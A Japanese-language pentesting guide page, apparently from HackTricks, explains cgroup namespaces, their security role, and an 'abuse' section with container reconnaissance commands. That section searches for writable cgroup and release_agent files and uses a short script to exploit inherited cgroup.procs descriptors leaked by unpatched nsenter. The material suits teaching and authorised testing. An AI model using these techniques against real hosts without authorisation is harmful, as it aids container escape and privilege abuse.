# <span class="translation-source-anchor" id="cgroup-namespace"></span>cgroup 名前空間

{{#include ../../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>概要

cgroup 名前空間は cgroup に取って代わるものでも、それ自体でリソース制限を適用するものでもありません。代わりに、プロセスから見た**cgroup 階層の表示方法**を変更します。つまり、可視の cgroup パス情報を仮想化し、ワークロードにはホスト全体の階層ではなく、コンテナ内に限定されたビューを見せます。

これは主に、可視性を高め、情報を減らすための機能です。環境を自己完結したもののように見せ、ホストの cgroup 構成に関する情報を漏らしにくくします。ささやかな効果に思えるかもしれませんが、ホストの構造が不必要に見えると、偵察に役立ったり、環境に依存するエクスプロイトチェーンを簡単にしたりする可能性があるため、依然として重要です。

## <span class="translation-source-anchor" id="operation"></span>動作

専用の cgroup 名前空間がないと、プロセスからホスト基準の cgroup パスが見え、実用上必要な範囲を超えてマシンの階層が露出することがあります。専用の cgroup 名前空間があると、`/proc/self/cgroup`や関連する情報は、コンテナ自身のビューにより限定されたものになります。これは、ワークロードにホストの情報が漏れにくい、よりすっきりとした環境を見せたい最新のランタイムスタックで特に役立ちます。

仮想化の影響は`/proc/<pid>/mountinfo`だけでなく、`/proc/<pid>/cgroup`にも及びます。別の cgroup 名前空間の視点から別のプロセスを読み取ると、自分の名前空間のルート外にあるパスは、先頭に`../`が付いた形で表示されます。これは、委譲されたサブツリーより上を見ていることを示す便利な手掛かりです。ラボ環境や侵害後の調査で役立つ注意点として、新しく作成した cgroup 名前空間では、多くの場合、`mountinfo`に新しいルートを正しく反映させる前に、**その名前空間内から cgroupfs を再マウント**する必要があります。そうしないと、`/..`のようなマウントルートが見えることがあります。これは、名前空間自体はすでに変更されていても、引き継がれたマウントが依然として祖先をルートとするビューを公開していることを意味します。<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="lab"></span>実習

次のコマンドで cgroup 名前空間を調べられます。

```bash
sudo unshare --cgroup --mount --fork bash
cat /proc/self/cgroup
cat /proc/self/mountinfo | grep cgroup
ls -l /proc/self/ns/cgroup
```

`mountinfo`に新しい cgroup 名前空間のルートをより明確に表示したい場合は、新しい名前空間内から cgroup ファイルシステムを再マウントし、もう一度比較してください。

```bash
mount --make-rslave /
umount /sys/fs/cgroup 2>/dev/null
mount -t cgroup2 none /sys/fs/cgroup 2>/dev/null
cat /proc/self/mountinfo | grep cgroup
```

また、次のコマンドでランタイムの動作を比較してください。

```bash
docker run --rm debian:stable-slim cat /proc/self/cgroup
docker run --rm --cgroupns=host debian:stable-slim cat /proc/self/cgroup
```

この変更は主にプロセスに何が見えるかに関するものであり、cgroup による制御が存在するかどうかに関するものではありません。

## <span class="translation-source-anchor" id="security-impact"></span>セキュリティへの影響

cgroup 名前空間は、**可視性を強化するレイヤー**として理解するのが最適です。それ自体では、コンテナに書き込み可能な cgroup マウント、広範なケイパビリティ、または危険な cgroup v1 環境がある場合に、コンテナからの脱出を防ぐことはできません。ただし、ホストの cgroup 名前空間が共有されていると、プロセスはシステムの構成についてより多くの情報を得られ、ホスト基準の cgroup パスとほかの観測結果を照合しやすくなる可能性があります。

**cgroup v2**では、委譲のルールがより厳格なため、名前空間の重要性が少し増します。階層が`nsdelegate`を指定してマウントされている場合、カーネルはcgroup名前空間を委譲境界として扱います。祖先の制御ファイルには委譲先がアクセスできないようにし、名前空間のルートでの書き込みは、`cgroup.procs`、`cgroup.threads`、`cgroup.subtree_control`など、委譲しても安全なファイルに制限されます。<sup>[[2]](#references)</sup>ただし、これだけで名前空間自体が脱出手段になるわけではありません。しかし、侵害されたワークロードが何を調べられるか、また安全にサブcgroupを作成できる場所は変わります。

そのため、この名前空間がコンテナ脱出に関する解説で主役になることはあまりありませんが、ホスト情報の漏えいを最小限に抑え、cgroupの委譲を制限するという広い目標には依然として寄与します。

## <span class="translation-source-anchor" id="abuse"></span>悪用

直接的な悪用価値は、主に偵察にあります。ホストのcgroup名前空間が共有されている場合は、見えるパスを比較し、ホストの情報を明らかにする階層の詳細を探します。

```bash
readlink /proc/self/ns/cgroup
cat /proc/self/cgroup
cat /proc/1/cgroup 2>/dev/null
cat /proc/self/mountinfo | grep cgroup
```

書き込み可能なcgroupパスも公開されている場合は、その可視性を利用して、危険なレガシーインターフェースを探します。

```bash
find /sys/fs/cgroup -maxdepth 3 -name release_agent 2>/dev/null -exec ls -l {} \;
find /sys/fs/cgroup -maxdepth 3 -writable 2>/dev/null | head -n 50
```

名前空間だけで即座に脱出できることはめったにありませんが、cgroupベースの悪用手法を試す前に環境を把握しやすくなることはよくあります。

攻撃経路の優先順位を決めるうえでは、実行環境を手早く確認するのも有効です。Dockerでは`--cgroupns=host|private`を指定でき、Podmanでは`host`、`private`、`container:<id>`および`ns:<path>`がサポートされています。特にPodmanでは、通常、デフォルトは**cgroup v1では`host`**、**cgroup v2では`private`** です。そのため、OCI設定全体を調べる前でも、cgroupのバージョンを特定するだけで、どちらの名前空間設定が有力かが分かります。

### <span class="translation-source-anchor" id="modern-v2-recon-is-this-a-delegated-subtree"></span>最新のv2環境での偵察：委譲されたサブツリーか？

最近のホストで注目すべき点は、多くの場合`release_agent`ではなく、現在のプロセスが、十分な可視性または書き込みアクセスを備えた委譲済みの**cgroup v2**サブツリー内にあるかどうかです。

```bash
stat -fc %T /sys/fs/cgroup
cat /sys/fs/cgroup/cgroup.controllers 2>/dev/null
cat /sys/fs/cgroup/cgroup.subtree_control 2>/dev/null
cat /sys/fs/cgroup/cgroup.events 2>/dev/null
```

解釈のポイント：

- `cgroup2fs`は、統合されたv2階層内にいることを意味します。そのため、v1専用の`release_agent`を使う従来の連鎖を、まず疑うのはやめましょう。
- `cgroup.controllers`には、親から利用可能なコントローラーが表示されます。これにより、現在のサブツリーから子へ引き継げる可能性のあるコントローラーが分かります。
- `cgroup.subtree_control`には、子孫に対して実際に有効になっているコントローラーが表示されます。
- `cgroup.events`には`populated=0/1`が表示されます。サブツリーが空になったかどうかの監視には便利ですが、v1の`release_agent`のようにホスト上でコードを実行する手段では**ありません**。

別のプロセスの名前空間を直接調べられるだけの権限がすでにある場合は、次のコマンドで表示を比較します。

```bash
nsenter -t <pid> -C -- bash
readlink /proc/self/ns/cgroup
cat /proc/self/cgroup
```

### <span class="translation-source-anchor" id="inherited-cgroup-v2-migration-descriptors"></span>継承された cgroup v2 移行用ファイル記述子

**より高い権限を持つプロセスが開いた、書き込み可能な `cgroup.procs` ファイル記述子**は、資格情報が変更された後も移行権限を保持することがあります。プライベートな cgroup 名前空間を作成しても、そのファイル記述子は無効になりません。管理者が `nsenter --join-cgroup` を使って攻撃者が制御する名前空間に入り、そこでプログラムを実行する場合は、この点を確認してください。`nsenter -C`とは異なり、`--join-cgroup`は新しいプロセスをターゲットの cgroup にも移動させます。パッチ未適用の util-linux では、特権を持つ状態で開かれたそのファイル記述子は、資格情報を落としてターゲットプログラムを実行した後も引き続き利用できることがあります。カーネルは、書き込み側の現在の UID だけでなく、そのファイル記述子に保存されたオープナーの資格情報を使って移行をチェックします。<sup>[[3]](#references)[[4]](#references)</sup>

実行されたプログラムから、まず継承されたファイルディスクリプターを探し、次に**書き込み側の PID 名前空間で見える使い捨て PID**を指定して試します。既存のファイルディスクリプターに書き込みます。`/proc/self/fd/N`または cgroup パスを開き直すと、現在の資格情報が使われるため、継承されたファイルディスクリプターなら機能する場合でも失敗することがあります。<sup>[[3]](#references)</sup>

```bash
for fd in /proc/$$/fd/*; do
  case "$(readlink "$fd" 2>/dev/null)" in
    */cgroup.procs) printf '%s -> %s\n' "${fd##*/}" "$(readlink "$fd")" ;;
  esac
done
# Set FD to an inherited writable cgroup.procs descriptor and PID to a test process.
python3 -c 'import os,sys; os.write(int(sys.argv[1]), (sys.argv[2]+"\n").encode())' "$FD" "$PID"
```

対象が現在の PID 名前空間の外にある場合は、ホスト側のプロセスがファイルディスクリプターを受け取り（たとえば`SCM_RIGHTS`経由で）、ホストから見える PID を指定する必要があります。移行に成功すると、ホストプロセスが移行先 cgroup のリソース制御またはフリーザー制御下に置かれることがありますが、これはホストコードの実行でも、自律的な権限昇格でも**ありません**。これには、特権を持つオペレーターがファイルディスクリプターを漏らすヘルパーを実行する必要があります。<sup>[[3]](#references)</sup>

`nsdelegate`を有効にすると、cgroup v2 はその名前空間内からの cgroup 名前空間境界を越えた移行を拒否します。実証された境界越えの効果には、ホスト側の中継が必要です。<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="full-example-shared-cgroup-namespace--writable-cgroup-v1"></span>具体例：cgroup名前空間の共有と書き込み可能なcgroup v1

cgroup名前空間だけでは、通常、脱出には不十分です。実際に権限昇格が起きるのは、ホストの情報を明らかにするcgroupパスと、書き込み可能なcgroup v1インターフェースが組み合わさった場合です。

```bash
cat /proc/self/cgroup
find /sys/fs/cgroup -maxdepth 3 -name release_agent 2>/dev/null
find /sys/fs/cgroup -maxdepth 3 -name notify_on_release 2>/dev/null | head
```

これらのファイルにアクセスでき、書き込みも可能なら、ただちに[cgroups.md](../cgroups.md)の`release_agent`を使った一連の悪用手順に移ります。コンテナ内からホスト上でコードを実行できるようになります。

書き込み可能なcgroupインターフェースがなければ、影響は通常、偵察に限られます。

## <span class="translation-source-anchor" id="checks"></span>確認項目

これらのコマンドの目的は、プロセスからプライベートなcgroup名前空間のビューが見えているか、あるいは必要以上にホストの階層構造を把握できているかを確認することです。

```bash
readlink /proc/self/ns/cgroup       # Namespace identifier for cgroup view
cat /proc/self/cgroup               # Visible cgroup paths from inside the workload
cat /proc/self/mountinfo | grep cgroup
stat -fc %T /sys/fs/cgroup          # cgroup2fs -> v2 unified hierarchy
cat /sys/fs/cgroup/cgroup.controllers 2>/dev/null
mount | grep cgroup
```

注目すべき点：

- 名前空間識別子が、対象としているホストプロセスの識別子と一致する場合、cgroup名前空間が共有されている可能性があります。
- `/proc/self/cgroup`に含まれるホストの情報を明らかにするパスや、`mountinfo`内の祖先をルートとするエントリは、直接悪用できない場合でも、偵察に役立ちます。
- `cgroup2fs`が使われている場合は、古いv1の機能がまだ使えると決めつけず、委譲、表示されるコントローラー、書き込み可能なサブツリーに注目してください。
- cgroupのマウントも書き込み可能であれば、可視性の問題ははるかに重要になります。

cgroup名前空間は、主要な脱出防止メカニズムではなく、可視性を強化する層として扱うべきです。ホストのcgroup構造を不必要に公開すると、攻撃者にとって偵察上の価値が生まれます。



## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [cgroup_namespaces(7) — Linuxマニュアルページ](https://man7.org/linux/man-pages/man7/cgroup_namespaces.7.html)
- [2] [Control Group v2 — Linuxカーネルドキュメント](https://docs.kernel.org/admin-guide/cgroup-v2.html)
- [3] [nsenter --join-cgroup は root の cgroup 移行権限を漏らす](https://github.com/util-linux/util-linux/security/advisories/GHSA-55fx-f4gg-cfhj)
- [4] [nsenter: 権限漏えいを防ぐため、参加後に cgroup.procs の fd を閉じる](https://github.com/util-linux/util-linux/commit/286dd3ff41526b582ef48830de239dffbaa61f90)
{{#include ../../../../../banners/hacktricks-training.md}}
